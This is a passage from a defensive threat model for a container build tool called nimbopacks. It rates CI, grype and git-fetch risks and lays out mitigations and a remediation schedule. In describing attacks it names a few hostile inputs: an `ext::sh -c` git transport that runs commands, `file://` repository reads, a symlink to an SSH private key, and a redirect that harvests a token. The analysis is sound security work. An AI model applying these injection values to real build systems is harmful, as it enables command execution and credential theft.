job, which the `verify` job consumes via `fromJSON(needs.changes.outputs.matrix)`.

**Containment that limits this to medium:** the trigger is `pull_request`, so a fork PR
has a read-only token and no secrets, and the job already runs attacker-supplied build
commands by design. The injection does not currently cross a privilege boundary. It is
worth fixing anyway because (a) the same pattern is one `pull_request_target` away from
critical, (b) it can corrupt CI results and mask a failing sample, and (c) the fix is five
lines.

**Not demonstrated:** no PR was opened against the public repository to prove it — doing so
would be an unauthorised test against a live project. The path from `find` output to
`$GITHUB_OUTPUT` is traced line by line above and relies only on documented git and
Actions behaviour.

**Phase 1 mitigation.**

1. In `affected-samples.sh`, validate every discovered name against
 `^[a-z0-9][a-z0-9._-]*/[a-z0-9][a-z0-9._-]*$` and `exit 1` on any that fails, naming the
 offending path. A sample directory that is not a plain token is a bug in every case.
2. Replace `echo "matrix=$matrix" >> "$GITHUB_OUTPUT"` with the heredoc-delimited form:
 ```bash
 { echo "matrix<<__EOF__"; printf '%s\n' "$matrix"; echo "__EOF__"; } >> "$GITHUB_OUTPUT"
 ```
3. Regression test: a shell test that feeds the script a crafted directory name and
 asserts a non-zero exit.

**Residual risk:** none for this class once names are charset-validated.

---

### CI-4 — No `CODEOWNERS`, so the security sign-off rule has no enforcement mechanism

| | |
|---|---|
| **Class** | Governance control defined in policy but not enforced by configuration |
| **STRIDE** | Tampering, Repudiation |
| **Severity** | **S3 Medium** |
| **Exploitability** | **E5 Trivial** |
| **Owner** | Security Engineer (author the file), repository admin (enable required review) |
| **Lenses** | Secure SDLC, Complete Mediation |

`.github/CODEOWNERS` does not exist — verified. `docs/security/README.md` requires
security sign-off on any PR touching `internal/toolchain`, `internal/utils/tlsutil`,
`pkg/backend`, or `.github/workflows`, and OpenSSF Scorecard's Branch-Protection check
expects it. Today that rule depends entirely on a reviewer remembering it.

**Phase 1 mitigation.** Add `.github/CODEOWNERS`:

```
* @NeoMotsumi
/internal/toolchain/ @NeoMotsumi
/internal/utils/ @NeoMotsumi
/pkg/backend/ @NeoMotsumi
/.github/workflows/ @NeoMotsumi
/docs/security/ @NeoMotsumi
/apko.yaml @NeoMotsumi
/melange.yaml @NeoMotsumi
/.grype.yaml @NeoMotsumi
```

A code owner must be a GitHub account, so today the repository owner is the only reviewer
GitHub can enforce against. Enabling "Require review from Code Owners" needs repository
admin rights.

**Residual risk:** CODEOWNERS without required-review branch protection is advisory. Both
halves are needed; the file is the half this repository can ship.

---

### CI-5 — Checkout credentials persist into steps that execute repository-controlled code

| | |
|---|---|
| **Class** | Credential persistence in the workspace (CWE-522) |
| **STRIDE** | Information disclosure |
| **Severity** | **S2 Low** currently |
| **Exploitability** | **E4 Easy** |
| **Owner** | Security Engineer |
| **Lenses** | Secrets management, Least Privilege, Defense in Depth |

`actions/checkout` defaults to `persist-credentials: true`, writing an
`http.extraheader` auth token into `.git/config` on the runner. Only `scorecard.yml:28`
disables it. In `samples.yml` the job then runs `verify-builds.sh`, which drives melange
builds whose `build.command` comes from `samples/**/nimpack.yaml` — repository-controlled
code reading a credential from the filesystem.

Impact is currently low because fork-PR tokens are read-only and the workflow default is
`contents: read`. It is a defence-in-depth gap, and the fix is one line per checkout.

**Phase 1 mitigation.** Add `persist-credentials: false` to every `actions/checkout` step
except those that must push. `commit-lint.yml` and the `changes` job need
`fetch-depth: 0` but not credentials.

**Residual risk:** none meaningful.

---

### CI-6 — Three actions still referenced by mutable tag; no runner egress control; no SAST/secret/vuln floor

| | |
|---|---|
| **Class** | Mutable third-party action reference (supply-chain tampering); missing CI security controls |
| **STRIDE** | Tampering |
| **Severity** | **S4 High** (tag pins) / **S3 Medium** (missing controls) |
| **Exploitability** | **E2 Hard** (requires compromising the action's repository or its tag) |
| **Owner** | Security Engineer |
| **Lenses** | Supply chain, Secure SDLC, CI/CD |

Still tag-referenced, so a tag move silently changes the code that runs:

| Reference | Locations |
|---|---|
| `actions/setup-go@v5` | `ci.yml:21,39,52`, `codeql.yml:29`, `samples.yml:62` |
| `golangci/golangci-lint-action@v9` | `ci.yml:25` |
| `github/codeql-action/upload-sarif@v4` | `scorecard.yml:45` |

These are exactly the references OpenSSF Scorecard's Pinned-Dependencies check flags
against the ≥ 8.0 target. Note `release.yml:24` already pins `setup-go` by SHA, so the
repository is internally inconsistent — further evidence this is an oversight.

Missing controls: no `step-security/harden-runner` (no egress allowlisting or
network-call audit on any job); no `govulncheck`; no `gitleaks`; no `gosec` in
`.golangci.yaml`; no OSV-Scanner.

**Status since this revision was written.** The three tag references above are now
SHA-pinned, `gitleaks` and `govulncheck` jobs exist in `ci.yml`, and `harden-runner` runs
on the `ci.yml` jobs. As of 2026-12-27 `gosec` is enabled in `.golangci.yaml`, so the
existing lint job enforces it; `_test.go` files are excluded, matching standalone gosec,
and suppressions use `// #nosec Gxxx -- reason`. `task gosec` runs the standalone tool.

**Phase 1 mitigation.** Keep `harden-runner` in `audit` mode until the real egress set is
known, then move it to `block`; enable `gosec` in `.golangci.yaml`.

**Residual risk:** `harden-runner` in `audit` mode detects but does not prevent. Move to
`block` after one week of audit data.

---

### CI-7 — Blanket `fix-state: unknown` suppression in `.grype.yaml`

| | |
|---|---|
| **Class** | Over-broad vulnerability suppression without per-finding justification |
| **STRIDE** | Information disclosure (of the project's true risk posture), Repudiation |
| **Severity** | **S3 Medium** |
| **Exploitability** | n/a — this is a policy defect, not an attack |
| **Owner** | Security Engineer |
| **Lenses** | Supply chain, Open Design |

`.grype.yaml` contains:

```yaml
ignore:
 - fix-state: unknown
```

This suppresses **every** finding whose fix state grype cannot determine — a category,
not a decision. It is a rule-shaped blanket waiver with no CVE list, no justification, and
no expiry, and it silently removes findings from the `update --check` gate that the public
exit-code contract (`0` clean / `1` at-or-above threshold / `2` error) is supposed to
report honestly.

The invariant "CVE matching is grype's job, Nimbopacks implements no suppression of its
own" is intact — the suppression lives in `.grype.yaml`, which is correct. The problem is
the *breadth* of this particular rule, not its location.

**Phase 1 mitigation.** Replace the category rule with explicit per-CVE entries, each
carrying a `vulnerability:` id and a reason, and back each with an **OpenVEX** document
under `docs/security/vex/` giving a machine-readable `not_affected` justification. If the
unknown-fix-state noise is genuinely unmanageable, downgrade rather than drop: keep those
findings visible in the report and exclude them from the `--fail-on` gate only, with a
dated review item.

**Residual risk:** per-CVE triage is ongoing work with an SLA (critical 7 days, high 30).
That is the intended cost. **Cross-reference:** Surface 6 below names the same capability
— repository-controlled CVE suppression — as an accepted-by-design risk for every
*consumer* repository, not only this one; naming both makes the position coherent.

---

## 9. Surface 6 — `nimbopacks update` / the grype invocation path

**STRIDE: Tampering, Information disclosure.**

Added in revision 2, which flagged this as a genuine gap: a surface that was simply
absent, which reads as "not considered" rather than "considered and accepted."

**Accepted risk, stated explicitly so it reads as a decision.** `internal/update` reads
`cfg.Update.GrypeConfig` — a `nimpack.yaml` field (`update.grype_config`,
`types.go:207`) — and passes it to `grype --config <path>` (`update.go:55`,
`grype.go:101-102`). A grype config can define `ignore` rules, and `update --check`'s exit
code is a **public contract** (`0` clean, `1` at-or-above threshold, `2` tool error) —
the contract CI pipelines gate merges on. So repository
content can steer which policy file governs the scan whose exit code gates the merge.
**This is intended design, not a defect:** `CLAUDE.md` states "CVE matching is grype's
job... Nimbopacks implements no suppression of its own... Triage goes through
`.grype.yaml`." A project must be able to triage its own CVEs, and the compensating
control is that `.grype.yaml` is reviewable source in the consumer's own repository. This
threat model is not asking to change that design.

### UPD-1 — `update.grype_config` is an unvalidated filesystem path, the one part that is *not* by design

| | |
|---|---|
| **Class** | Unvalidated config-supplied filesystem path (CWE-22), exactly parallel to CFG-1 |
| **STRIDE** | Information disclosure, Tampering |
| **Severity** | **S2 Low** |
| **Exploitability** | **E4 Easy** |
| **Owner** | Security Engineer |
| **Lenses** | Input handling, Complete Mediation |

Unlike the suppression-by-design capability above, `update.grype_config`'s path has **no
validation and no `srcDir` containment check** — the same class of defect as CFG-1's
`ca_cert_paths`, just lower severity because the worst outcome is grype reading or failing
to read an unexpected file, not exfiltration into a published image. It is strange to
harden one path field (`ca_cert_paths`) and not the other (`grype_config`) in the same
codebase, and it is free to fix alongside CFG-1 — same mitigation shape, same
`config.Validate` call site.

**Phase 1 mitigation.** Add `update.grype_config` containment (resolve + reject anything
outside `srcDir`, same helper as CFG-1 mitigation 1) to `config.Validate` (CFG-4
Mitigation A's call site).

**Residual risk:** none for this class once containment is enforced. The accepted
suppression-by-design risk above is unaffected — this only closes the path-handling gap
around it.

**Status 2027-01-02: fixed,** together with UPD-3, in `internal/update/policy.go`. The same check covers
`vex-documents` and links.

### UPD-3 — A project's grype policy can overwrite files and replace the CVE database (fixed)

| | |
|---|---|
| **Class** | External control of file name or path (CWE-73), untrusted configuration (CWE-15) |
| **STRIDE** | Tampering, Elevation of privilege |
| **Severity** | **S4 High** |
| **Exploitability** | **E5 Trivial** — one line in `.grype.yaml`, run by `nimbopacks update` |
| **Owner** | Security Engineer |

**Evidence.** grype reads all its settings from one file, and `update` used the project's. Measured on
2027-01-02 with grype v0.122.0: `file: <path>` in a project's `.grype.yaml` replaced a file outside the
project with the scan report, and `log.file` emptied another. `db.update-url` would let the project supply
its own vulnerability database, which was not tried.

**Mitigation.** Only settings that decide which findings count are taken from a policy inside the project.
They are written to a new file, and grype runs in an empty directory, where it cannot find the original.
Anything else is ignored with a warning. The operator's own file, outside the project, is used as it is.

**Residual.** The accepted suppression risk above: a project can still hide its own findings.

### UPD-2 — grype parses files from the application, unsandboxed (ADR-0007)

| | |
|---|---|
| **Class** | Parsing attacker-influenced files (CWE-20), resource exhaustion (CWE-400) |
| **STRIDE** | Elevation of privilege, Denial of service |
| **Severity** | **S3 Medium** |
| **Exploitability** | **E2 Hard** — needs a parser bug in grype |
| **Owner** | Security Engineer |

`update` used to give grype only apko's SBOM. It now also gives it the image, which holds whatever the
build produced: JARs, binaries and package manifests that an upstream repository or a dependency chose.
grype runs as the invoking user, outside a sandbox, but without the secrets in nimbopacks' environment
(RUN-4). A password inside a proxy URL or a `GRYPE_*` URL, such as a database mirror, still reaches it.

**Mitigation.** nimbopacks itself never unpacks the image: it copies files from tar to tar, no archive
name becomes a path on the host, and the JSON it parses is limited to 1 MiB. The pinned, verified grype
(TCH-1) is written in Go, so a parser bug is more likely to be a crash or memory exhaustion than code
execution, and a failed scan exits `2` instead of passing.

**Residual.** A hostile build can make the scan slow or fail. `exclude` paths in `.grype.yaml` now hide
files from the image scan, which is the same accepted risk as `ignore` rules above.

---

## 9A. Surface 7 — Upstream source fetch and the registry push path

**Status: approved 2027-01-02, with the residual risks stated in each entry.** The design is [ADR-0006](../adr/0006-upstream-source-and-multi-arch.md), and references like
"A5" point to its decisions. §1.2 required this surface to be modelled before the first
line of remote-source code merges, and required a model of push authentication once a
first-class push path exists. ADR-0006 creates both. The scores below are for the threat
as it would exist **without** the mitigation, so they show why each mitigation is
mandatory. The residual after mitigation is stated for each.

**STRIDE: Tampering, Information disclosure, Elevation of privilege, Denial of service.**

**The governing fact.** `source.git.url` is repository content, so a fork PR controls it.
Before ADR-0006, the only network peers a build talked to were Wolfi, GitHub releases (the
toolchain) and the registry the operator named. After it, a build fetches from a host the
PR author chose, and the host side processes what comes back.

### SRC-1 — The host's `git` parses a repository chosen by an attacker

| | |
|---|---|
| **Class** | Parser exposure of a privileged process to hostile input (CWE-20) |
| **STRIDE** | Elevation of privilege, Denial of service |
| **Severity** | **S5 Critical** unsandboxed (code runs as the CI user, next to signing credentials) |
| **Exploitability** | **E2 Hard** (needs a reachable bug in `git`'s fetch or checkout path); E3 once a public CVE exists and hosts lag on patches |
| **Owner** | Principal Architect (`internal/source`), Security Engineer (sign-off) |

**Attack path.** A PR sets `url` to a server the attacker controls. The server sends a pack
or tree built to trigger a bug in `git`. Recent clone-time RCEs (CVE-2024-32002,
CVE-2025-48384) needed submodules, but the next one may not.

**Mitigation (ADR-0006 A5).** `git` runs inside bubblewrap, with no `/home`, a cleared
environment, one writable directory and only network access shared. A missing `bwrap`
fails the build, and an unsandboxed fetch needs the invocation-only
`--fetch-sandbox none`. Submodules, LFS smudge, hooks and fsmonitor are disabled, and
`protocol.allow=never` allows https only. Measured 2026-12-27: the sandboxed fetch works
against GitHub, and `/home` does not exist inside it.

**Residual.** S4/E1: an escape needs a `git` bug **and** a bubblewrap or kernel bug.
Inside the sandbox, a compromised `git` can still write anything into `/src`, which the
build then consumes. That is no worse than the attacker's own source, which is what is
being built anyway. DoS: `--depth 1` and a context timeout bound the fetch, but there is
no byte cap (S2/E5, accepted). `--fetch-sandbox none` restores the S5 exposure, and it is
the operator's choice (§2.1).

### SRC-2 — Option or transport injection through `url` or `ref`

| | |
|---|---|
| **Class** | Argument injection (CWE-88); command execution through a git transport (`ext::`) |
| **STRIDE** | Elevation of privilege, Information disclosure |
| **Severity** | **S5 Critical** (`ext::sh -c …` runs a command; `file://` reads host repositories into the image) |
| **Exploitability** | **E5 Trivial** (one field in a PR) |

**Mitigation (A3, A5), in two independent layers.** First, at load: `url` must be
`https` with a host and no userinfo, query, fragment or leading `-`, and `ref` must match
a charset that cannot begin with `-`. Second, at fetch: `protocol.allow=never
protocol.https.allow=always` refuses every other transport, even if validation is
bypassed, and positional arguments follow `--`. **Residual:** none known for this class
while both layers hold. A test pins each layer separately.

### SRC-3 — A CI runner's network position is used to fetch internal code and publish it

| | |
|---|---|
| **Class** | Confused deputy (server-side request forgery through the build); secret disclosure |
| **STRIDE** | Information disclosure |
| **Severity** | **S4 High** (private source ends up in a pushed, possibly public image) |
| **Exploitability** | **E4 Easy** (needs a runner that can reach an internal git server, plus a pipeline that builds PRs and pushes) |

**Mitigation (A5, A7).** The fetch never uses ambient credentials: credential helpers and
the user's global and system git config are off, and `$HOME` is absent. Redirects are
off. `NIMBOPACKS_SOURCE_HOSTS`, an operator-only variable, limits fetches to the hosts it
names (another port needs `host:port`; set but empty is an error). **Residual:** when the variable is unset, internal servers that need no
authentication can still be reached. The default stays open so that local use works
without setup. **Recommendation:** every CI pipeline that builds untrusted PRs sets
`NIMBOPACKS_SOURCE_HOSTS`. The CI docs will say so.
**Limit of this control:** it covers the source fetch only. Build commands have network access, so
an untrusted config can still contact any host the runner can reach, and services on its `localhost`
(measured 2027-01-02). Keep runners that build
untrusted configs off internal networks.

### SRC-4 — The private-repository token leaks

| | |
|---|---|
| **Class** | Credential exposure (CWE-522) |
| **STRIDE** | Information disclosure |
| **Severity** | **S4 High** |
| **Exploitability** | **E4 Easy** without the mitigation (a PR points `url` at an attacker host and gets the token in the `Authorization` header) |

**Mitigation (A10).** The token is used only when `NIMBOPACKS_SOURCE_HOSTS` is set and
names the URL's host. A token without a host list fails the build. The token is written
to a `0600` file, mounted read-only into the sandbox as `GIT_CONFIG_GLOBAL`, scoped to
`http.https://<host>/`, and deleted when the fetch ends. It never appears on a command
line, and it can't follow a redirect, because redirects are off. **Residual:** a `git`
bug that runs code inside the sandbox (SRC-1) can read the token. The impact is limited
to that token, so S3/E2. **Also residual:** `nimpack.yaml` chooses which repository on a listed
host is fetched, so an untrusted config can have any repository the token can read built
into an image. Use a token that can read only the repositories being built, and do not set
it for builds of untrusted pull requests. The token is kept from melange, apko and grype by
RUN-4's allowlist; before that, the build itself could read it. Ctrl-C and SIGTERM also delete the file
(before 2027-01-02 they left it behind). SIGKILL or a crash still leaves it, in the work directory.

### SRC-5 — The fetched tree reaches outside itself

| | |
|---|---|
| **Class** | Link following (CWE-59), path traversal (CWE-22) |
| **STRIDE** | Information disclosure, Tampering |
| **Severity** | **S4 High** (a symlink to `~/.ssh/id_ed25519` copied into a published image) |
| **Exploitability** | **E5 Trivial** (commit a symlink upstream) — *unverified* whether melange's `--source-dir` copy follows links; this entry assumes it does |

**Mitigation (A6, A9).** Before anything reads the tree, an `Lstat` walk refuses
absolute and escaping symlinks, device files, FIFOs and sockets, and removes `.git`.
`source.overlay` uses CFG-1's containment check, and symlinks in the overlay are refused.
**Residual:** none known for fetched trees. **Finding carried over:** the same symlink
question applies to *local* project trees today, before ADR-0006, and is not covered by
any entry in this document. It should be filed as its own item: either test melange's
copy behaviour or apply A6's walk to every source tree.

### SRC-6 — A staged-build directory is swapped between runners

| | |
|---|---|
| **Class** | Tampering with a build intermediate (CWE-345, insufficient verification of data authenticity) |
| **STRIDE** | Tampering |
| **Severity** | **S5 Critical** (replaced APKs reach a published image) |
| **Exploitability** | **E3 Moderate** (needs write access to the CI artifact store, or a compromised runner for one arch) |

**Mitigation (ADR-0006 C2, C3), and what it does not do.** `stage.json` is checked
against the config (name, version, commit, plan hash, archs) and a hash of the source
files. That catches a mismatched or stale stage. It is a **consistency** check, not an **authenticity** check: each
stage's signing key travels inside the stage directory. **Residual:** S5/E3, accepted, and
documented in the ADR. The integrity of a stage directory rests on the CI artifact store.
**Recommendation:** pipelines record a sha256 or build attestation of each stage artifact
in the producing job and check it in the consuming job. A later ADR may make nimbopacks do
this itself.

### REG-1 — Pushing uses ambient registry credentials, and the repository chose the destination

| | |
|---|---|
| **Class** | Confused deputy (the operator's credentials, the repository's choice of target) |
| **STRIDE** | Tampering, Spoofing |
| **Severity** | **S4 High** before ADR-0006: `--push` with no `--tag` pushes to a name taken from `project.name` (the CFG-2 crossing) |
| **Exploitability** | **E3 Moderate** (needs a pipeline that runs `--push` on untrusted configs) |

**Mitigation (B6, B7).** `--push` requires `--tag`, so the destination always comes from
the invocation. Nimbopacks pushes the tarball itself, with the Docker
config keychain. It checks every digest in the tarball, and that the scanned image is the one
being pushed, before it sends anything (ADR-0008).
**Residual:** credentials stay ambient. Every registry the user is logged into can be
reached by the nimbopacks process, though only the `--tag` target is written.
The archive is not signed, so whoever can replace it between the scan and the push decides what is
pushed, unless `push --digest` is given the digest that the build printed. The repository still decides *what* is built. That is by design (§4.0).

---

## 10. STRIDE coverage matrix

| Surface | S | T | R | I | D | E |
|---|:-:|:-:|:-:|:-:|:-:|:-:|
| 1 — Untrusted `nimpack.yaml` | — | CFG-2,3,4 | — | **CFG-1**, CFG-2 | CFG-4 | CFG-3 |
| 2 — Toolchain downloads | TCH-2 | **TCH-1**, TCH-2 | — | — | TCH-3 | **TCH-1** |
| 3 — TLS / custom CAs | TLS-1, TLS-2 | TLS-1 | — | **TLS-3** | TLS-2 | — |
| 4 — Container runner | — | RUN-1 | — | **RUN-4** | — | **RUN-1**, RUN-2, RUN-3 |
| 5 — GitHub Actions | **CI-1**, CI-2 | **CI-1**, CI-3, CI-4, CI-6 | CI-2, CI-4, CI-7 | CI-5, CI-7 | — | **CI-2** |
| 6 — `update` / grype | — | UPD-1, **UPD-3** | — | UPD-1 | UPD-2 | UPD-2, UPD-3 |

Bold = the primary category for that threat. Repudiation is thin across the product
because a local CLI has no audit log to attack; it appears only where release provenance
is at stake.

---

## 11. Prioritised remediation list

Ordered by `severity × exploitability`, then by cost to fix, and sequenced explicitly
within each tranche: when a tranche is over-subscribed, the order an item is picked in
would otherwise decide the execution order and silently override the prioritisation this
document just derived. If only the first N of a tranche land, the N
that land should be the N that were chosen. One branch and one PR each. Dates assume a
2026-10-23 start and the SLA in `docs/security/README.md` (critical 7 days, high 30 days).

### P0 — Start now, in this order

| Seq | Threat | Action | S×E | Owner | Due |
|---|---|---|---|---|---|
| 1 | **`tlsutil` split** | Move `MelangeEnvVars`/`ImageCACertInstallStep`/the `${{ }}` tokens to `pkg/backend/wolfi/`; keep path containment, PEM parsing, and bundle/fingerprint logic in `internal/utils/tlsutil.go` (TLS-2 mitigation 1) | n/a — architecture prerequisite | Security Engineer | **2026-10-24** |
| 2 | **CFG-4** | Call `config.Validate` from `pipeline.Build` and `update.Run` (Mitigation A); add a 1 MiB cap and a `schema_version` check. The cheapest item in the list and the precondition for items 7, 8, and 17 below — ranked by what it unblocks, not by its own score | S3·E5 | Security Engineer | **2026-10-25** |
| 3 | **CFG-1** | `srcDir` containment + mandatory PEM parsing in `LoadCACerts` (lands on the split from item 1); flip `inject_into_image` to default **false** with the `nil`-state warning (ADR-0002) | S4·E4 | Security Engineer | **2026-10-27** |
| 4 | **TCH-1** | `toolchain.lock` committed as `go:embed` at `internal/toolchain/toolchain.lock`, never CWD-resolved; mandatory SHA-256 verification before install; temp-file-then-rename; `fetchVerified` preserves the no-token-to-CDN split | S5·E4 | Security Engineer | **2026-10-28** |
| 5 | **TCH-2** | Exact asset-name allowlist keyed off the same lock; delete the substring/denylist matcher | S4·E2 | Security Engineer | **2026-10-29** |
| 6 | **CI-1** | Pin Wolfi packages by exact version in `wolfi-act`; split push and sign into separate steps | S5·E2 | Security Engineer | **2026-10-30** |
| 7 | **CI-2** | Ancestor-of-`main` guard in `release.yml` (repo side) **+ admin: tag protection ruleset on `v*`** | S5·E3 | Security Eng + **repository admin** | **2026-10-30** |

### P1 — Within 30 days

| # | Threat | Action | S×E | Owner | Due |
|---|---|---|---|---|---|
| 8 | **CFG-2** | `project.name` charset validation (`^[a-z0-9][a-z0-9._-]{0,62}$`) **shipped with generate-time normalisation in `cmd/nimbopacks/main.go`** — the charset alone regresses `init` → `build` | S4·E3 | Security Engineer | 2026-11-22 |
| 9 | **CFG-3** | `project.version` charset validation, replaced regex `^[0-9]+(\.[0-9]+){0,3}$`; reject `${{`; fuzz `config.Load`. **Land after item 10 (RUN-1)** — RUN-1 is a severity multiplier for this item | S3·E3 | Security Engineer | 2026-11-22 |
| 10 | **RUN-1** | Remove the silent docker fallback; require explicit `--runner docker`; make the valid `--runner` set backend-supplied, not hardcoded in `cmd/` | S4·E4 | Principal Architect + Security Engineer | 2026-11-22 |
| 11 | **TLS-1** | Remove `tls.insecure` from `nimpack.yaml` via the four-step sequence against CFG-4's `KnownFields(true)`; wire `NewTLSConfig` after removal | S3·E5 | Security Engineer | 2026-11-22 |
| 12 | **CI-6** | SHA-pin the remaining actions; add `gitleaks`, `govulncheck`, `harden-runner` (audit) and `gosec` | S4·E2 | Security Engineer | 2026-11-22 |
| 13 | **TLS-3** | Move the CA bundle to the **per-build work dir** (`cache.NewBuildWorkDir`) at `0600`, never `CacheDir`'s shared root; confirm `cache clean` removes it; `.gitignore` entry; signal-safe cleanup | S3·E3 | Security Engineer | 2026-11-22 |
| 14 | **CI-3** | Charset-validate sample names; heredoc `$GITHUB_OUTPUT` write | S3·E4 | Security Engineer | 2026-11-22 |
| 15 | **CI-4** | Add `.github/CODEOWNERS`; **admin: enable required Code Owner review** | S3·E5 | Security Eng + **repository admin** | 2026-11-22 |
| 16 | **CI-7** | Replace the blanket `fix-state: unknown` rule with per-CVE entries + OpenVEX docs | S3·n/a | Security Engineer | 2026-11-22 |
| 17 | **UPD-1** (done 2027-01-02) | `update.grype_config` containment check, same helper as CFG-1 mitigation 1. Trivial to pair with item 3 (CFG-1) since it is the same mitigation shape and the same `config.Validate` call site | S2·E4 | Security Engineer | 2026-11-22 |

### P2 — Backlog, scheduled

| # | Threat | Action | S×E | Owner | Target |
|---|---|---|---|---|---|
| 18 | **TLS-2** | Append custom CAs to system roots in the sandbox (`update-ca-certificates`, emitted from `pkg/backend/wolfi/` per item 1) instead of overriding `SSL_CERT_FILE`; route toolchain downloads through `NewTLSConfig` (**after** item 11) | S3·E4 | Security Engineer | 2026-12-15 |
| 19 | **TCH-1 ph.2** | cosign keyless verification + SLSA provenance for melange/apko/grype | S5·E2 | Security Engineer | 2026-12-15 |
| 20 | **CI-5** | `persist-credentials: false` on all non-pushing checkouts | S2·E4 | Security Engineer | 2026-12-15 |
| 21 | **TCH-3** | Client timeout, tar entry cap, lower `maxBinaryBytes`; regression test locking in the existing traversal defence | S2·E2 | Security Engineer | 2026-12-15 |
| 22 | **RUN-2** | Gate the sysctl on `runner.environment == 'github-hosted'`; document the self-hosted guidance | S2·E5 | Security Engineer | 2026-12-15 |
| 23 | **RUN-3** | ADR recording why the tool image ships `bash` and why that does not apply to produced images | S2·E1 | CTO + Security Engineer | 2026-12-15 |

### Items that need repository admin rights

Neither can be landed by a pull request, so neither is closed by merging the work above.

- **Tag protection ruleset on `v*`** (item 7). Of limited value on its own: the repo-side
 ancestor guard in item 7 does not substitute for it.
- **Branch protection on `main`** — required CODEOWNERS review, required status checks,
 signed commits, linear history, no force pushes (items 7, 15). CODEOWNERS (item 15)
 does nothing without "require review from Code Owners" enabled.

Track these separately from the P0/P1 items above. Bundling them with work that *can* ship
in a pull request risks their being forgotten once that work closes.

---

## 12. Verification gaps in this revision

Stated plainly so the next revision knows what to close:

1. **No Docker in this environment.** Nothing requiring melange, apko, a grype scan, or an
 image build could be executed. CFG-1's final hop, CFG-3's second-order expansion
 semantics, and RUN-1's actual docker-runner privilege level all rest on code reading
 plus documented upstream behaviour, not on execution. Each is flagged in place.
 **Independently re-checked:** CFG-1's last hop is sound and stronger than
 originally rated — the only `AppendCertsFromPEM` in the tree is unreachable dead code,
 confirmed by `grep`, so the claim is not an inference. RUN-1 is correctly scoped and not
 overstated — declining to claim container escape and instead claiming only the silent
 control downgrade was the right call under this environment's constraints. CFG-3's
 second-order half (melange re-expanding a literal `${{` inside the version) remains
 genuinely unverified and is now split from its confirmed first-order half (§4) so the
 uncertainty does not spread to the stronger claim.
2. **No live testing against the public repository.** CI-3 was traced statically; opening
 a crafted PR to prove it would be unauthorised testing.
3. **melange's source was not audited.** The second-order `${{ }}` expansion rules
 (CFG-3) and the docker runner's container configuration (RUN-1) are upstream behaviour.
 A follow-up should read melange's expansion implementation directly.
4. **`internal/remote/` is unwritten** and therefore unmodelled (§1.2).
5. **No fuzzing was run.** `go test -fuzz` targets over `config.Load` and the generate-time
 name normaliser are proposed in items 8 and 9 of §11 but have not been executed.

## 13. Review and maintenance

- **Review cadence:** every minor release, and on any change to a §1.1 surface.
- **Security sign-off** is required on PRs touching `internal/toolchain`,
 `internal/utils/tlsutil`, `pkg/backend`, or `.github/workflows` — enforced via CI-4 once
 CODEOWNERS and branch protection land.
- **Next revision must add:** `internal/remote/` when it exists; the registry push path;
 anything that introduces a network listener or an auth surface (which voids §1.3).
- **ADRs owned by the Principal Architect, tracked from this document:**
 ADR-0001 (backend-abstraction baseline) will cite this document for the `tlsutil`
 Wolfi leak (TLS-2) and for `--runner` as a Wolfi concept in the CLI surface (RUN-1);
 ADR-0002 will cover the `types.TLSConfig` changes (CFG-1, TLS-1, TLS-2) as one set; a
 separate short ADR covers RUN-3. The named trust principle (§2.1) and the
 `project.name` three-grammar overload (CFG-2) both carry into `docs/spec/nimpack-v1.md`
 as normative text, with `image.repository` recorded there as a known v2 gap. §4.1's
 schema-mutability window closes the day that spec lands.
